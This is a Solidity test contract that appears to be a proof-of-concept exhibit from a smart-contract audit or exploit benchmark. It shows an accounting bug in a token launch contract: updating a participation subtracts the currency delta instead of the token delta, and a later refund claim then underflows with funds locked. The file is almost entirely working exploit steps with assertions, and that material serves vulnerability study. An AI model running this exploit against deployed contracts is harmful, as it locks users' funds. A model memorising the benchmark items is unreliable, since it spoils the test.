// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_312_L00_r2 is ExhibitHarness {
    bytes32 constant GID_A = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
    bytes32 constant GID_B = "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb";

    function _mkGroup(bytes32 gid) internal {
        CurrencyConfig memory cc = CurrencyConfig({tokenPriceBps: 2 * 10 ** 18, isEnabled: true});
        LaunchGroupSettings memory s = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** 18,
            minTokenAmountPerUser: 500 * 10 ** 18,
            maxTokenAmountPerUser: 3000 * 10 ** 18,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(gid, address(currency), cc, s);
    }

    function _participate(bytes32 gid, bytes32 pid, bytes32 uid, address u, uint256 tok) internal {
        ParticipationRequest memory r = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: gid,
            launchParticipationId: pid,
            userId: uid,
            userAddress: u,
            tokenAmount: tok,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(r));
        vm.startPrank(u);
        currency.approve(address(launch), 2 * tok);
        launch.participate(r, sig);
        vm.stopPrank();
    }

    function _claimData(bytes32 gid, bytes32 pid, bytes32 uid, address u) internal view returns (bytes memory) {
        ClaimRefundRequest memory r = ClaimRefundRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: gid,
            launchParticipationId: pid,
            userId: uid,
            userAddress: u,
            requestExpiresAt: block.timestamp + 1 hours
        });
        return abi.encodeWithSelector(Launch.claimRefund.selector, r, _signRequest(abi.encode(r)));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _mkGroup(GID_A);
        _mkGroup(GID_B);

        // --- before probe: user2 legitimately claims a refund on group A ---
        _participate(GID_A, "pA1", "uidA", user2, 500 * 10 ** 18);
        vm.prank(manager);
        launch.setLaunchGroupStatus(GID_A, LaunchGroupStatus.COMPLETED);
        vm.prank(user2);
        bool okBefore = _probe("claimRefund", address(launch), _claimData(GID_A, "pA1", "uidA", user2));
        assertTrue(okBefore, "before probe failed");

        // --- attack: user1 corrupts own token accounting via updateParticipation ---
        _attacker(user1);
        _participate(GID_B, "pB1", "uidB", user1, 1000 * 10 ** 18);
        UpdateParticipationRequest memory ur = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GID_B,
            prevLaunchParticipationId: "pB1",
            newLaunchParticipationId: "pB2",
            userId: "uidB",
            userAddress: user1,
            tokenAmount: 500 * 10 ** 18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        vm.prank(user1);
        launch.updateParticipation(ur, _signRequest(abi.encode(ur)));

        // userTokens was decremented by the CURRENCY delta (1000e18) instead of the token delta (500e18)
        assertEq(launch.getUserTokensByLaunchGroup(GID_B, "uidB"), 0, "accounting not corrupted");

        // --- after probe: user1's fresh refund claim is now bricked (underflow) ---
        vm.prank(manager);
        launch.setLaunchGroupStatus(GID_B, LaunchGroupStatus.COMPLETED);
        vm.prank(user1);
        bool okAfter = _probe("claimRefund", address(launch), _claimData(GID_B, "pB2", "uidB", user1));
        assertFalse(okAfter, "refund claim not blocked");

        // user1 paid 2000, got 1000 back, and the remaining 1000 currency is locked in the contract
        assertEq(currency.balanceOf(user1), 1000 * 10 ** 18, "unexpected user1 balance");
        assertGe(currency.balanceOf(address(launch)), 1000 * 10 ** 18, "locked funds missing");
    }
}
